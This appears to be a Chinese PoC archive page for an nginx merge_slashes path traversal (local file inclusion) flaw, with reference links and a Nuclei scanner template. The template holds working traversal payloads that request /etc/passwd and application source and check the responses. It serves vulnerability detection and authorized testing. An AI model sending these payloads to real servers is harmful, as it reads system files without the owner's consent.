---
title: 'nginx-merge-slashes-path-traversal: Nginx Server - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: f5
product: nginx
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nginx-merge-slashes-path-traversal.yaml
biupoc_url: https://poc.biu.life/ti/YmkJ48EWyqfG0-2g63GLxVvLMoqpQUwDSPwaxfwItEu3mkLwLEfwhq27aipmmcpSwC8sN0bTUTdeM38qQdLwolqYXvXp1Bc6tB5p_mw5TYAmgzdtO47SkOnfyFY
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/nginx_merge_slashes_path_traversal/
- https://medium.com/@0nlymohammed/nginx-merge-slashes-path-traversal-bc3793fc1594
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nginx-merge-slashes-path-traversal.yaml
- https://www.acunetix.com/vulnerabilities/web/path-traversal-via-misconfigured-nginx-alias/
- https://hakaisecurity.io/nginx-alias-traversal/insights-blog/
- https://angelica.gitbook.io/hacktricks/network-services-pentesting/pentesting-web/nginx
- https://medium.com/appsflyerengineering/nginx-may-be-protecting-your-applications-from-traversal-attacks-without-you-even-knowing-b08f882fd43d
- https://s4e.io/tools/nginx-server-local-file-inclusion
- https://davidhamann.de/2022/08/14/nginx-alias-traversal/
- https://hacktricks.wiki/en/pentesting-web/file-inclusion/index.html
- https://github.com/zapstiko/Bug-Bounty/blob/main/Nginx
---

# nginx-merge-slashes-path-traversal: Nginx Server - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YmkJ48EWyqfG0-2g63GLxVvLMoqpQUwDSPwaxfwItEu3mkLwLEfwhq27aipmmcpSwC8sN0bTUTdeM38qQdLwolqYXvXp1Bc6tB5p_mw5TYAmgzdtO47SkOnfyFY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：nginx
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nginx server is vulnerable to local file inclusion.

## PoC

```yaml
id: nginx-merge-slashes-path-traversal

info:
  name: Nginx Server - Local File Inclusion
  author: dhiyaneshDk
  severity: high
  description: Nginx server is vulnerable to local file inclusion.
  reference:
    - https://github.com/detectify/ugly-duckling/blob/master/modules/crowdsourced/nginx-merge-slashes-path-traversal.json
    - https://medium.com/appsflyer/nginx-may-be-protecting-your-applications-from-traversal-attacks-without-you-even-knowing-b08f882fd43d
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 3
  tags: exposure,config,lfi,nginx,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}///////../../../etc/passwd"
      - "{{BaseURL}}/static///////../../../../etc/passwd"
      - "{{BaseURL}}///../app.js"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
          - "app.listen"
        part: body
        condition: or

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100dde369eefb3ff4de26e19d231f0fa65594419b2a1c21cad3ba1589d01db30928022003c2e3f2ba63b68f3731edc12ad190155fc6fd75c91e5097125dc7e8f998c77a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nginx-merge-slashes-path-traversal-nginx-server-local-file-inclusion.yaml`](../../pocs/2025/2025_nginx-merge-slashes-path-traversal-nginx-server-local-file-inclusion.yaml)


## 参考链接

- https://docs.escape.tech/documentation/platform/vulnerabilities/nginx_merge_slashes_path_traversal/
- https://medium.com/@0nlymohammed/nginx-merge-slashes-path-traversal-bc3793fc1594
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/nginx-merge-slashes-path-traversal.yaml
- https://www.acunetix.com/vulnerabilities/web/path-traversal-via-misconfigured-nginx-alias/
- https://hakaisecurity.io/nginx-alias-traversal/insights-blog/
- https://angelica.gitbook.io/hacktricks/network-services-pentesting/pentesting-web/nginx
- https://medium.com/appsflyerengineering/nginx-may-be-protecting-your-applications-from-traversal-attacks-without-you-even-knowing-b08f882fd43d
- https://s4e.io/tools/nginx-server-local-file-inclusion
- https://davidhamann.de/2022/08/14/nginx-alias-traversal/
- https://hacktricks.wiki/en/pentesting-web/file-inclusion/index.html
- https://github.com/zapstiko/Bug-Bounty/blob/main/Nginx
